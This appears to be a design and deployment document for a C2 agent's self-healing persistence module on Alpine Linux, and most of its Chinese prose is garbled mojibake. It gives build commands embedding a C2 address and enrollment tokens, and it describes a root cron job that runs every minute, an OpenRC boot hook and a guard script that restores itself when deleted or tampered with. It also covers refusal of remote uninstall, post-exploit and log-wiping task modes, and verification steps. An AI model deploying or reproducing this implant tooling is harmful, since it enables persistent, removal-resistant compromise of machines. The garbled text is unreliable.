# Agent 鑷剤瀹堟姢涓庢寔涔呭寲寮哄寲锛坕nternal/selfheal锛?
> 浠呯敤浜庝竴娆℃€у疄楠岃櫄鎷熸満銆俙-watchdog` / `-selfheal` 榛樿鍏抽棴锛涘彧鏈夋樉寮忓紑鍚垨浣跨敤鍐呭祵榛樿鍊肩殑
> `agent-selfheal` 涓撶敤浜х墿鏃舵墠浼氬畨瑁呭畧鎶ゃ€俙-uninstall` 鏄?*鏈湴 CLI 涓撶敤**鐨勬竻鐞嗗叆鍙ｃ€?
## 1. 鏈哄埗鎬昏

```
OpenRC local.d (/etc/local.d/atomic-agent.start)   鈹€鈹€ 寮€鏈烘墽琛?鈹€鈹?root crontab 姣忓垎閽熶竴鏉?(* * * * *)               鈹€鈹€ 鍏滃簳鎷夎捣 鈹€鈹?                                                               鈻?             /root/atomic-agent-guard.sh (0700, 鍐呭祵瀹屾暣鍛戒护琛?
                               鈹?exec
                               鈻?   guardian: agent -watchdog -selfheal ...   鈫?鎸佹湁 flock 鍗曞疄渚嬮攣 + 鍐?/run/atomic-lab/atomic-agent.pid
                               鈹?鎷夎捣瀛愯繘绋嬶紙鍚屼簩杩涘埗 + -child锛岀嫭绔嬭繘绋嬬粍锛孭deathsig=SIGTERM锛?                               鈻?   child:    agent -child ...                鈫?鍞竴杩炴帴 C2 鐨勮繘绋嬶紱姣?30s 鐢?guardian 鑷剤鍚姩椤?```

- **鍗曞疄渚嬮攣**锛坄lock_unix.go`锛歀inux `flock(LOCK_EX|LOCK_NB)`锛沗lock_windows.go`锛歚LockFileEx` 浠呯敤浜庡湪 Windows 涓婅窇娴嬭瘯锛夛細
  - 椤跺眰杩涚▼锛堟櫘閫氭ā寮忔垨 guardian锛夊惎鍔ㄦ椂涓€寰嬪姞閿侊紝閿佹枃浠?`/run/atomic-lab/lock-<sha256(key)[:16]>.lock`锛宬ey 涓?`agent:<agent-id>`锛堟棤 agent-id 鏃?`name:<selfheal-name>`锛夈€?  - 鍚屼竴 `agent-id` 鐨勭浜屼釜瀹炰緥绔嬪嵆浠ラ€€鍑虹爜 **3** 闈欓粯閫€鍑猴紝涓嶆敞鍐屻€佷笉韪㈡帀绗竴涓細璇濄€傝 `SIGKILL` 鏃跺唴鏍歌嚜鍔ㄩ噴鏀?flock锛屼笉浼氱暀涓嬧€滃兊灏搁攣鈥濄€?  - guardian 鐨勫瓙杩涚▼甯?`-child` 涓斾笉缁ф壙閿?fd锛圙o 榛樿 `O_CLOEXEC`锛夛紝鏄敮涓€璺宠繃鍔犻攣鐨勮繘绋嬨€?  - 瀹堟姢杩涚▼琚潃鍚庯紝pid 鏂囦欢鍙兘娈嬬暀锛屼絾閿侀殢杩涚▼娑堜骸鑷姩閲婃斁锛屼笅涓€娆℃媺璧峰彲鐩存帴鑾峰緱閿併€?- **瀹堟姢鐩戠潱**锛坄supervise.go` + `proc_linux.go`锛夛細
  - guardian 鐢ㄥ悓涓€鍙墽琛屾枃浠?+ 杩囨护鍚庣殑鍘熷鍙傛暟 + `-child` 鍚姩瀛愯繘绋嬶紱杩囨护浼氬幓鎺?`-watchdog/-selfheal/-selfheal-name/-selfheal-root/-lock-dir/-child/-uninstall`锛岄伩鍏嶉€掑綊鎴愪负鏂扮殑 guardian銆?  - 瀛愯繘绋嬮€€鍑猴紙姝ｅ父閫€鍑?/ 宕╂簝 / 琚?`SIGTERM` / 琚?`SIGKILL`锛夆啋 绛夊緟閫€閬垮悗閲嶅惎锛?*1s 鈫?2s 鈫?4s 鈥?涓婇檺 30s**锛涘瓙杩涚▼杩炵画绋冲畾杩愯 鈮?0s 鍚庨€€閬块噸缃负 1s銆?  - guardian 鏀跺埌 `SIGTERM/SIGINT`锛堜粎鏈湴 uninstall / 鍏虫満锛夆啋 鍚戝瓙杩涚▼**杩涚▼缁?*鍙?SIGTERM锛岀瓑 5s锛屽啀 SIGKILL锛岀劧鍚庨€€鍑轰笖涓嶅啀閲嶅惎銆?  - 瀛愯繘绋嬭鏀惧叆鐙珛杩涚▼缁勶紙`Setpgid`锛夊苟璁剧疆 `Pdeathsig=SIGTERM`锛涘彟澶栧瓙杩涚▼鍚姩鏃惰捣涓€涓?goroutine锛坄WatchParent`锛屾瘡 500ms 妫€鏌?`getppid()`锛夛紝guardian 琚?`SIGKILL` 鍚庡瓙杩涚▼鍦ㄧ害 0.5s 鍐呰嚜琛岄€€鍑猴紝閬垮厤瀛ゅ効 child 涓庨噸鍚悗鐨勬柊 guardian 瀛愯繘绋嬪苟瀛樸€?- **鑷剤鍚姩椤?*锛坄selfheal.go`锛実uardian 姣?30s 鎵ц涓€娆?`Ensure`锛屽惎鍔ㄦ椂绔嬪嵆鎵ц涓€娆★級锛?  1. `<root>/root/<name>-guard.sh`锛堢湡瀹炰富鏈?`/root/atomic-agent-guard.sh`锛屾ā寮?**0700**锛夛細鍞竴鍚畬鏁村懡浠よ锛堝惈 enrollment token锛夌殑鏂囦欢锛沗exec` guardian銆?  2. `<root>/etc/local.d/<name>.start`锛坄/etc/local.d/atomic-agent.start`锛屾ā寮?**0755**锛夛細OpenRC `local` 鏈嶅姟鎵ц鐨勫惎鍔ㄩ挬瀛愶紱**涓嶅惈浠讳綍 enrollment 鏉愭枡**锛屽彧鏄悗鍙?`nohup "$GUARD" >>"$LOG" 2>&1 </dev/null &`銆?  3. `<root>/var/spool/cron/crontabs/root`锛坮oot 鑷繁鐨?crontab锛屾ā寮?0600锛夛細鍦ㄦ枃浠舵湯灏剧淮鎶や竴涓爣璁板潡
     ```
     # atomic-lab-selfheal:atomic-agent begin
     * * * * * /root/atomic-agent-guard.sh >>/root/atomic-agent-guard.log 2>&1
     # atomic-lab-selfheal:atomic-agent end
     ```
     姣忓垎閽熷皾璇曟媺璧?guard 鑴氭湰锛沢uardian 娲荤潃鏃舵柊杩涚▼鎷夸笉鍒伴攣 鈫?閫€鍑虹爜 3 鈫?鏃犳搷浣溿€俫uardian 琚?`SIGKILL` 鍚庢渶杩熺害 1 鍒嗛挓鐢?crond 閲嶆柊鎷夎捣銆侫lpine BusyBox crond 涓?Vixie/cronie 閮借鍙栬 spool 鏂囦欢锛涙爣璁板潡涔嬪鐨勭敤鎴锋潯鐩師鏍蜂繚鐣欍€?  4. `/root/atomic-agent-guard.log`锛歭ocal.d/cron 閽╁瓙閲嶅畾鍚戠殑 guardian/child 杈撳嚭锛堝惈 C2 鏃ュ織锛夈€?  - 鑷剤妫€鏌ワ細鏂囦欢缂哄け 鈫?閲嶅缓锛坄created`锛夛紱鍐呭琚敼 鈫?鍘熷瓙閲嶅啓锛坄restored`锛夛紱鏉冮檺琚敼锛堥潪 Windows锛夆啋 淇锛沜rontab 鍧楃己澶?琚鏀?閲嶅 鈫?鍚堝苟涓哄敮涓€姝ｇ‘鍧楋紱姣忔淇鍐?INFO 鏃ュ織 `self-heal: artifact ensured`銆?  - 鍐欏叆浣跨敤鈥滃悓鐩綍涓存椂鏂囦欢 + chmod + rename鈥濓紝涓嶄細鐣欎笅鍗婃埅鑴氭湰銆?- **鏃犺繙绋嬪仠鐢?鍗歌浇寮€鍏?*锛?  - `cmd/agent/main.go` 鐨?`-uninstall` 鍙瓨鍦ㄤ簬鏈湴 CLI銆?  - `internal/agent/postexploit.go`锛氬綋 agent 澶勪簬 self-heal 妯″紡锛坄-selfheal`锛屾垨浣滀负 guardian 鐨?`-child` 涓斿甫 `ATOMIC_SELFHEAL_ACTIVE=1`锛夋椂锛?    - 杩滅▼浠诲姟 `persist_uninstall` 涓€寰嬫嫆缁濓細`status=error, error_code=ERR_SELFHEAL_PROTECTED`锛屼笉鍒犻櫎浠讳綍鏂囦欢锛?    - 杩滅▼浠诲姟 `evasion_clean` 鐨?`log_paths/history_paths/extra` 鑻ユ寚鍚戣嚜鎰堜笁浠跺锛坓uard 鑴氭湰 / local.d 閽╁瓙 / crontab 鏂囦欢锛夋垨瀹冧滑鐨勪换涓€绁栧厛鐩綍锛屾暣鏉?clean 琚嫆缁濓紙`ERR_SELFHEAL_PROTECTED`锛夛紝涓嶆墽琛屼换浣曞垹闄わ紱
    - 涓嶅瓨鍦?`selfheal_disable/selfheal_stop/selfheal_uninstall/watchdog_stop/...` 浠诲姟绫诲瀷锛堣繑鍥?`ERR_UNSUPPORTED_TASK`锛夛紝`atomiccore` / `stressonly` 鏋勫缓涓嶇紪璇戞寔涔呭寲妯″潡銆?  - 鍥犳鍙湁鑳藉湪涓绘満涓婃墽琛屾湰鍦板懡浠ょ殑杩愮淮鑰咃紙`-uninstall`锛夋垨鏈湴 root 鎵嶈兘鍋滅敤锛汣2 浠诲姟鏃犳硶鍏抽棴瀹堟姢鎴栧垹闄ゆ寔涔呭寲銆?- **鏈湴鍗歌浇**锛坄selfheal.UninstallLocal`锛孋LI `-uninstall`锛夛細
  1. 璇?`/run/atomic-lab/<name>.pid`锛坓uardian 鎴?plain `-selfheal` 妯″紡鐧昏鐨?PID锛夛紱
  2. 鍦?Linux 涓婃牳瀵硅 PID 鐨?`/proc/<pid>/cmdline` 鍚簩杩涘埗鍚嶆垨 `-watchdog`/`-child` 鎵嶅彂 `SIGTERM`锛堥伩鍏嶈鏉€澶嶇敤 PID锛夛紝绛?guardian 鍋滄帀瀛愯繘绋嬪苟閫€鍑猴紙榛樿 12s锛岃秴鏃?SIGKILL锛夛紱闈?Linux 浠?best-effort kill锛?  3. 鍒犻櫎 PID 鐧昏銆侀攣鏂囦欢銆乬uard 鑴氭湰銆乴ocal.d 閽╁瓙銆佹棩蹇楋紝骞朵粠 root crontab 绉婚櫎鏍囪鍧楋紙鍏朵粬 crontab 鏉＄洰淇濈暀锛涜嫢 crontab 鍙湁鎴戜滑鐨勫潡鍒欏垹闄よ鏂囦欢锛夈€?
## 2. CLI / 鐜鍙橀噺 / 鏋勫缓鏈熼粯璁ゅ€?
| flag | 榛樿 | 鐜鍙橀噺 | 璇存槑 |
|---|---|---|---|
| `-watchdog` | 鍏?| `ATOMIC_WATCHDOG=1` | guardian 鐩戠潱妯″紡锛氭寔閿併€佸啓 PID 鐧昏銆佹媺璧峰苟閲嶅惎 `-child` 瀛愯繘绋嬶紱涓嶈繛 C2 |
| `-selfheal` | 鍏?| `ATOMIC_SELFHEAL=1` | 瀹夎骞舵瘡 30s 淇鑷剤鍚姩椤广€傚彲涓?`-watchdog` 缁勫悎锛堟帹鑽愶紝guardian 鍐呰繍琛?healer锛夛紝涔熷彲鍗曠嫭鐢紙鏅€?agent 杩涚▼鍐呰繍琛?healer锛屽畨瑁呯殑鍚姩椤逛互 `-watchdog -selfheal` 鎷夎捣 guardian锛?|
| `-selfheal-name` | `atomic-agent` | `ATOMIC_SELFHEAL_NAME` | 鍚姩椤?閿佺櫥璁板悕锛屾竻娲椾负 `[A-Za-z0-9_-]` |
| `-selfheal-root` | 绌猴紙鐪熷疄鏍癸級 | `ATOMIC_SELFHEAL_ROOT` | 娴嬭瘯鐢ㄨ矾寰勫墠缂€锛涜缃悗鎵€鏈夊惎鍔ㄩ」钀藉湪 `<root>/root`銆乣<root>/etc/local.d`銆乣<root>/var/spool/cron/crontabs/root`锛宻tate dir 涓?`<root>/run/atomic-lab` |
| `-lock-dir` | 绌?| `ATOMIC_LOCK_DIR` | 閿佷笌 PID 鐧昏鐩綍锛涚┖鍒?`/run/atomic-lab`锛堜笉鍙啓鍥為€€ `<tmp>/atomic-lab`锛夛紱璁剧疆 `-selfheal-root` 鏃朵负 `<root>/run/atomic-lab` |
| `-child` | 鍏?| `ATOMIC_SELFHEAL_CHILD=1` | **鍐呴儴鐢?*锛氳烦杩囧姞閿?瀹堟姢/鑷剤锛屾寜 `ATOMIC_SELFHEAL_ACTIVE/NAME/ROOT/PARENT_PID` 杩愯骞剁洃瑙?guardian 瀛樻椿 |
| `-uninstall` | 鍏?| 鈥?| **鏈湴娓呯悊**锛氬仠鎺夌櫥璁扮殑 guardian/agent 骞跺垹闄ゅ惎鍔ㄩ」鍚庨€€鍑猴紱C2 鏃犳硶瑙﹀彂 |

鏋勫缓鏈?`-X` 榛樿鍊硷紙绌?= 鍏筹級锛歚main.defaultWatchdog=1`銆乣main.defaultSelfHeal=1`銆乣main.defaultSelfHealName=atomic-agent`銆乣main.defaultAgentID=<鍥哄畾 id>`锛沗-watchdog=false`/`-selfheal=false` 鍙鐩栥€俙main()` 鐜板湪鎬讳細瑙ｆ瀽鍑轰竴涓潪绌?agent-id锛坄-agent-id` / `ATOMIC_AGENT_ID` / `defaultAgentID` / `defaultAgentIDPrefix+random` / 闅忔満 `agent-<32hex>`锛夛紝guardian 浼氭妸瀹冨浐瀹氫紶缁欐瘡娆￠噸鍚殑 child锛屼繚璇佸悓涓€杩愯鍛ㄦ湡鍐呰韩浠戒笌閿?key 涓嶅彉銆?
## 3. 閮ㄧ讲锛圓lpine OpenRC 瀹為獙 VM锛?
鍓嶇疆锛氫粎涓€娆℃€у疄楠?VM锛涘凡鏈?`/etc/local.d` 涓?OpenRC `local` 鏈嶅姟鍦?`default` runlevel锛堟湰浠撳簱姝ゅ墠 VM-PERSIST 鎶ュ憡涓殑 VM 宸叉弧瓒筹級銆?
1. **鏋勫缓/鎷疯礉浜х墿**锛圵indows 涓绘満绀轰緥锛屽嚟鎹彇鑷?`lab-credentials.txt` 鐨?`enrollment.persist.*`銆乣agent.server_pin_spki_sha256`锛屼笉鎵撳嵃 token锛夛細
   ```powershell
   $cred = @{}
   Get-Content .\lab-credentials.txt | Where-Object { $_ -match '^[A-Za-z0-9_.]+=' } | ForEach-Object { $k,$v = $_ -split '=',2; $cred[$k]=$v }
   $ld = "-s -w -X main.defaultC2=10.0.2.2:1995" +
         " -X main.defaultEnrollID=$($cred['enrollment.persist.id'])" +
         " -X main.defaultEnrollToken=$($cred['enrollment.persist.token'])" +
         " -X main.defaultPin=$($cred['agent.server_pin_spki_sha256'])" +
         " -X main.defaultWatchdog=1 -X main.defaultSelfHeal=1 -X main.defaultSelfHealName=atomic-agent" +
         " -X main.defaultAgentID=vm-persist-1"
   $env:GOOS='linux'; $env:GOARCH='amd64'; $env:CGO_ENABLED='0'
   go build -trimpath -ldflags $ld -o artifacts\agent-selfheal-linux-amd64 .\cmd\agent
   ```
   鏈粨搴撳凡鎸変笂杩板弬鏁版瀯寤?`artifacts/agent-selfheal-linux-amd64`锛圫HA-256 瑙?`artifacts/agent-selfheal-linux-amd64.sha256`锛夈€傚畠鍐呭祵 `enrollment.persist` 涓庨粯璁?`vm-persist-1`锛涘彲鐢?`-agent-id <鍏跺畠>` 瑕嗙洊銆?2. **涓婁紶骞跺仠鏃у疄渚?*锛堝厛纭繚娌℃湁鏃х殑鏃犻攣 agent 鍦ㄥ悓 id 杩愯锛涙棫浜岃繘鍒朵笉鎸侀攣锛屾棤娉曢潬閿佷簰鏂ワ級锛?   ```sh
   scp artifacts/agent-selfheal-linux-amd64 root@VM:/root/agent-selfheal
   # VM 涓婏細
   chmod 700 /root/agent-selfheal
   ps w | grep -E '/root/(agent|agent-selfheal)' | grep -v grep
   kill <鏃?agent 鐨?PID>            # 鏃у疄渚嬫棤閿侊紱绛夊叾閫€鍑猴紝閬垮厤鍚?id 鍙屽疄渚?   # 鍙€夛細鏃?persist_install 鐣欎笅鐨?/etc/cron.d/atomic-persist銆亊/.profile 鍧椼€?etc/rc.local 鍧椾笉鍐嶉渶瑕?   # 锛坈rond 鍚敤鍚庢棫 cron 鍗充娇鎷夎捣涔熷彧鑳芥嬁鍒伴攣閫€鍑虹爜 3锛屼絾寤鸿娓呯悊鏃ф潯鐩紝淇濇寔鍗曚竴鏉ユ簮锛?   ```
3. **棣栨鍚姩 guardian**锛堜骇鐗╁凡鍐呭祵 `-watchdog -selfheal` 榛樿鍊硷紝鍙笉鍐嶉噸澶嶄紶锛涙樉寮忎紶涔熷彲锛夛細
   ```sh
   nohup /root/agent-selfheal -agent-id vm-persist-1 -heartbeat 10s -log-level info \
       -enable-post-exploit -post-exploit-roots /root,/tmp,/etc/cron.d \
       >>/root/agent-selfheal.log 2>&1 &
   ```
   鑻ヤ娇鐢ㄦ湭鍐呭祵榛樿鍊肩殑鏅€氭瀯寤猴細`nohup /root/agent -watchdog -selfheal -selfheal-name atomic-agent -agent-id vm-persist-1 -c2 ... -enroll-id ... -enroll-token ... -pin ... -heartbeat 10s ... >>log 2>&1 &`銆?4. **纭鍚姩椤瑰凡瀹夎**锛坓uardian 鍚姩鍚庣珛鍗?Ensure锛夛細
   ```sh
   ls -l /root/atomic-agent-guard.sh /etc/local.d/atomic-agent.start /var/spool/cron/crontabs/root
   # 鏈熸湜 -rwx------ guard.sh锛?rwxr-xr-x local.d/atomic-agent.start锛?rw------- crontabs/root
   tail -n 5 /root/atomic-agent-guard.log
   grep -A2 'atomic-lab-selfheal:atomic-agent begin' /var/spool/cron/crontabs/root
   ps -eo pid,ppid,args | grep agent-selfheal | grep -v grep
   # 鏈熸湜鎭板ソ涓€涓甫 -watchdog 鐨?guardian + 涓€涓甫 -child 鐨?child锛屼笖 child 鐨?PPID == guardian PID
   ```
5. **鍚敤 crond锛堝垎閽熺骇鍏滃簳锛涙鍓嶄负閬垮厤鍙屽疄渚嬭€岀鐢紝鐜板湪鏈?flock 鍙畨鍏ㄥ惎鐢級**锛?   ```sh
   rc-update add crond default
   rc-service crond start        # 鑻ュ凡鍦ㄨ繍琛屽彲蹇界暐
   rc-status default | grep -E 'local|crond'
   ```
   `local` 鏈嶅姟璐熻矗寮€鏈猴紱`crond` 璐熻矗杩愯鏈?guardian 琚?SIGKILL 鍚?鈮? 鍒嗛挓閲嶆柊鎷夎捣銆備粎寮€鍏朵腑涓€涓篃鑳藉伐浣滐紙鍙湁 `local` 鏃?guardian 琚潃闇€绛夐噸鍚墠鎭㈠锛夈€?
## 4. 楠岃瘉娓呭崟锛圓lpine VM 瀹炴祴锛?
- [ ] **C2 涓婄嚎**锛欳2 API/鎺у埗鍙版樉绀?`vm-persist-1` online锛宍enroll_id=enr_...persist...`锛沗ps` 鍙湁 1 涓?guardian + 1 涓?child銆?- [ ] **鏉€ child 鑷姩鎭㈠**锛歚kill -9 <CHILD_PID>` 鈫?guardian 鏃ュ織鍑虹幇 `watchdog: child exited; restarting`锛岀害 1s锛堢ǔ瀹氬悗锛夋垨閫€閬夸笂闄愬唴鍑虹幇鏂?PID 鐨?`watchdog: child started`锛汣2 閲嶆柊 online锛実uardian PID 涓嶅彉銆?- [ ] **鏉€ guardian 鑷姩鎭㈠**锛歚kill -9 <GUARDIAN_PID>` 鈫?child 绾?0.5s 鍐呭洜 `Pdeathsig/watchparent` 閫€鍑猴紱鈮? 鍒嗛挓 crond 鎷夎捣 guard 鈫?鏂?guardian+child锛沗/root/atomic-agent-guard.log` 鏈夋柊 `self-heal watchdog starting`锛沗ps` 浠嶅彧鏈?2 涓繘绋嬶紱C2 online銆?- [ ] **鍚姩椤硅嚜鎰?*锛?  ```sh
  rm -f /etc/local.d/atomic-agent.start /root/atomic-agent-guard.sh
  sed -i '/atomic-lab-selfheal:atomic-agent begin/,/atomic-lab-selfheal:atomic-agent end/d' /var/spool/cron/crontabs/root
  sleep 35
  ls -l /root/atomic-agent-guard.sh /etc/local.d/atomic-agent.start
  grep -c 'atomic-lab-selfheal:atomic-agent begin' /var/spool/cron/crontabs/root   # 鏈熸湜 1
  grep 'self-heal: artifact ensured' /root/atomic-agent-guard.log | tail -n 5
  ```
  鏈熸湜 30s 鍐呬笁浠跺鍏ㄩ儴鎭㈠锛坄action=created`/`restored`锛夛紝crontab 鍏跺畠琛屼繚鐣欍€?- [ ] **绡℃敼鎭㈠**锛歚echo hacked > /root/atomic-agent-guard.sh; chmod 644 /etc/local.d/atomic-agent.start; sleep 35; ls -l ...` 鈫?guard 鍐呭/0700銆乴ocal.d 0755 鍧囨仮澶嶏紝鏃ュ織 `content repaired`/`mode repaired`銆?- [ ] **鍗曞疄渚?*锛歡uardian 杩愯鏃舵墽琛?  ```sh
  /root/agent-selfheal -watchdog -selfheal -agent-id vm-persist-1 -heartbeat 10s ...; echo "exit=$?"
  ```
  鏈熸湜绔嬪嵆 `exit=3`锛屾棤绗簩涓繘绋嬨€丆2 浼氳瘽涓嶈韪€備篃鍙洿鎺ヨ繍琛?`/root/agent-selfheal -agent-id vm-persist-1`锛堝悓 id 椤跺眰瀹炰緥锛夐獙璇佽繑鍥?3銆?- [ ] **鐪熼噸鍚?*锛歚reboot` 鍚庝笉 SSH 瑙﹀彂锛岀瓑绾?10鈥?0s锛汣2 鏄剧ず online锛宍ps` 浠?1 guardian + 1 child锛宍/root/atomic-agent-guard.log` 鏈夋湰娆″惎鍔ㄦ棩蹇楋紱`rc-status` 鏄剧ず `local`銆乣crond` started銆?- [ ] **杩滅▼涓嶅彲鍋滅敤**锛欳2 涓嬪彂 `persist_uninstall`锛坄-enable-post-exploit` 宸插紑锛夆啋 缁撴灉 `status=error, error_code=ERR_SELFHEAL_PROTECTED`锛涗笅鍙?`evasion_clean {"extra":["/root/atomic-agent-guard.sh"]}` 鎴?`{"extra":["/root"]}` 鈫?`ERR_SELFHEAL_PROTECTED`锛涗笅鍙?`selfheal_disable`/`watchdog_stop` 绛?鈫?`ERR_UNSUPPORTED_TASK`銆備箣鍚?`ls -l` 涓変欢濂椾粛鍦ㄣ€佽繘绋嬩粛鍦ㄣ€?- [ ] **鏈湴鍗歌浇**锛?  ```sh
  /root/agent-selfheal -uninstall -selfheal-name atomic-agent
  # 鑻ヨ繍琛屾椂鐢ㄤ簡 -selfheal-root / -lock-dir锛岄渶瑕佸甫鐩稿悓鍙傛暟
  ps -eo pid,ppid,args | grep -E 'agent-selfheal|atomic-agent-guard' | grep -v grep   # 搴旀棤杈撳嚭
  ls -l /root/atomic-agent-guard.sh /etc/local.d/atomic-agent.start                  # 搴斾笉瀛樺湪
  grep atomic-lab-selfheal /var/spool/cron/crontabs/root                              # 搴旀棤杈撳嚭锛堝叾瀹?crontab 琛屼繚鐣欙級
  sleep 70; ps ... # 浠嶆棤鏂拌繘绋嬶紙cron/local.d 鏉＄洰宸插垹锛?  ```
- [ ] **Linux 鍘熺敓鍗曟祴**锛堝湪 VM 閲岃窇浜ゅ弶缂栬瘧鐨勬祴璇曚簩杩涘埗锛岃鐩栫湡瀹?flock銆丼IGTERM/SIGKILL銆佽繘绋嬬粍銆丳deathsig銆乧rontab 鏂囦欢鎿嶄綔锛夛細
  ```powershell
  $env:GOOS='linux'; $env:GOARCH='amd64'; $env:CGO_ENABLED='0'
  go test -c -o artifacts\selfheal-linux-amd64.test ./internal/selfheal
  ```
  ```sh
  scp artifacts/selfheal-linux-amd64.test root@VM:/tmp/selfheal.test
  chmod 700 /tmp/selfheal.test && /tmp/selfheal.test -test.v
  ```
  鏈熸湜鍏ㄩ儴 PASS锛堟祴璇曞彧鍦ㄤ复鏃剁洰褰曞啓鏂囦欢銆佺敤娴嬭瘯鍔╂墜杩涚▼锛屼笉瑙︾鐪熷疄 /etc 鎴?C2锛涗笉瀹夎浠讳綍鎸佷箙鍖栵級銆?
## 5. 娴嬭瘯涓庡凡楠岃瘉鑼冨洿锛堟湰娆″湪 Windows 涓绘満锛?
宸叉墽琛岋細

```powershell
gofmt -l cmd/agent internal/agent internal/selfheal
go test ./internal/selfheal/... ./internal/persist/... ./internal/agent/... ./cmd/agent -count=1
go vet ./internal/selfheal/... ./internal/agent/... ./internal/persist/...
GOOS=linux GOARCH=amd64 CGO_ENABLED=0 go test -c -o <tmp>/selfheal-linux-amd64.test ./internal/selfheal
GOOS=linux GOARCH=amd64 CGO_ENABLED=0 go test -c -o <tmp>/agent-linux-amd64.test ./internal/agent
GOOS=linux GOARCH=amd64 CGO_ENABLED=0 go build -o <tmp>/agent-selfheal-check-linux-amd64 ./cmd/agent
```

- **Windows 瀹炶窇閫氳繃**锛坄internal/selfheal`锛岀湡瀹炲瓙杩涚▼ + Windows `LockFileEx`锛夛細
  - 鑴氭湰鐢熸垚锛歡uard/local.d/cron 鍐呭銆乻hell 寮曞彿銆佹晱鎰?token 涓嶈繘鍏?0755 閽╁瓙锛?  - crontab 鍧楀箓绛夈€侀噸澶?绡℃敼鍧楀悎骞躲€佷繚鐣欏閮ㄦ潯鐩紱
  - `Ensure` 鍒涘缓 + 閲嶅鏃犳搷浣?+ 鍒犻櫎 guard 鍚庨噸寤?+ 鏀瑰唴瀹规仮澶?+ 鍒犻櫎 cron 鍧楁仮澶?+锛堥潪 Windows锛夋潈闄愪慨澶嶏紱
  - `RemoveArtifacts` / `UninstallLocal`锛堟棤瀛樻椿杩涚▼鍦烘櫙锛夊垹闄や骇鐗┿€佷繚鐣欏閮?crontab锛?  - `IsProtectedOrAncestor`锛氫笁浠跺銆佸叾鐖剁洰褰曘€乺oot 鍓嶇紑鍒や负鍙椾繚鎶わ紱鏃犲叧鏂囦欢/鍏勫紵鏂囦欢涓嶈浼わ紱
  - `ChildArgs` / `GuardianArgs` 杩囨护涓庤鑼冨寲绋冲畾锛?  - 鍗曞疄渚嬮攣锛氬悓杩涚▼绗簩鍙ユ焺鍐茬獊銆佽法杩涚▼鍐茬獊锛坄AlreadyRunningError` 甯?PID锛夈€佹寔閿佽繘绋嬭 Kill 鍚庨攣鑷姩閲婃斁銆佷笉鍚?agent-id 浜掍笉闃诲锛?  - `Supervise`锛氬瓙杩涚▼閫€鍑虹爜 7 杩炵画閲嶅惎銆侀€€閬垮簭鍒?`50ms鈫?00ms鈫?00ms鈫?50ms(涓婇檺)`銆佺ǔ瀹氳繍琛?鈮tableAfter 鍚庨€€閬块噸缃?`40鈫?0鈫?60ms`銆佸閮?Kill 瀛愯繘绋嬪悗閲嶅惎銆佸彇娑?ctx 鍚庡仠姝㈠瓙杩涚▼涓斾笉鍐嶉噸鍚€佸惎鍔ㄥけ璐ワ紙浜岃繘鍒朵笉瀛樺湪锛夐€€閬匡紱
  - `Guardian` 闆嗘垚锛堟祴璇曡繘绋嬪唴锛夛細PID 鐧昏銆乧hild 鐜鏍囪锛坄ATOMIC_SELFHEAL_CHILD/ACTIVE/NAME/ROOT/PARENT_PID`锛夈€乧hild 鍙傛暟鍚?`-child`/鍥哄畾 `-agent-id` 涓斾笉鍚?`-watchdog`/鏃?selfheal 鍊笺€佷笁浠跺瀹夎瀹屾暣銆佸垹闄?guard 鑴氭湰鍚庡懆鏈?healer 鑷姩鎭㈠銆佸彇娑堝悗鐧昏娓呯悊銆?  - `internal/agent` 鏂板瀹堟姢娴嬭瘯锛歛rmed 鏃?`persist_uninstall` 缁?`persistTask` 涓?`dispatchPostExploit` 鍧囪繑鍥?`ERR_SELFHEAL_PROTECTED` 涓?cron 鏂囦欢浠嶅湪锛沝isarmed 瀵圭収鍙甯稿垹闄わ紱`evasion_clean` 鎸囧悜 guard 鑴氭湰 / `/root` 鐖剁洰褰?/ local.d 閽╁瓙鍧囪鎷掍笖浜х墿瀹屽ソ锛宒isarmed 瀵圭収浠嶈兘娓呯悊鏅€氭棩蹇楋紱鏈煡 `selfheal_*`/`watchdog_*`/`uninstall` 浠诲姟绫诲瀷鍧?`ERR_UNSUPPORTED_TASK`銆?- **浜ゅ弶缂栬瘧閫氳繃锛圵indows 涓绘満锛屾湭鍦?Linux 杩愯锛?*锛歚GOOS=linux go test -c ./internal/selfheal`銆乣./internal/agent` 涓?`go build ./cmd/agent` 鍧囬€€鍑?0锛沗go vet`锛圵indows host 鍙?`GOOS=linux` 鐨?selfheal 鍖咃級閫€鍑?0銆?- **闇€ Alpine VM 瀹炴祴锛圵indows 鏃犳硶楠岃瘉锛?*锛氱湡瀹?Linux `flock(2)` 琛屼负锛圵indows 鍗曟祴璧扮殑鏄?`LockFileEx`锛夛紱`Setpgid` 鍚戣繘绋嬬粍鍙?SIGTERM/SIGKILL锛沗Pdeathsig`锛沗WatchParent` 鐨?`getppid()` 閲?Parent 妫€娴嬶紱`/proc/<pid>/cmdline` 鐨勫嵏杞借繘绋嬫牎楠屼笌淇″彿锛沗/var/spool/cron/crontabs/root` 琚?BusyBox crond 璇诲彇涓庢瘡鍒嗛挓鎷夎捣锛汷penRC `local.d` 寮€鏈烘墽琛岋紱鐪熷疄閲嶅惎鍚庤嚜鍚紱C2 渚т笂绾?韪㈢嚎瑙傚療銆偮? 鐨勬竻鍗曞嵆涓?VM 瀹炴祴姝ラ銆?- **闈?Linux 闄愬埗**锛歚proc_other.go` 浠?`Process.Kill()` 鐩存帴瀛愯繘绋嬶紙鏃犺繘绋嬬粍銆佹棤 Pdeathsig銆佹棤 WatchParent锛夛紝`stopProcess` 涓?best-effort锛涗粎鐢ㄤ簬鍦?Windows 涓婅窇閫昏緫娴嬭瘯锛岀敓浜х洰鏍囦负 Linux/amd64銆?
## 6. 闄愬埗涓庢敞鎰忎簨椤?
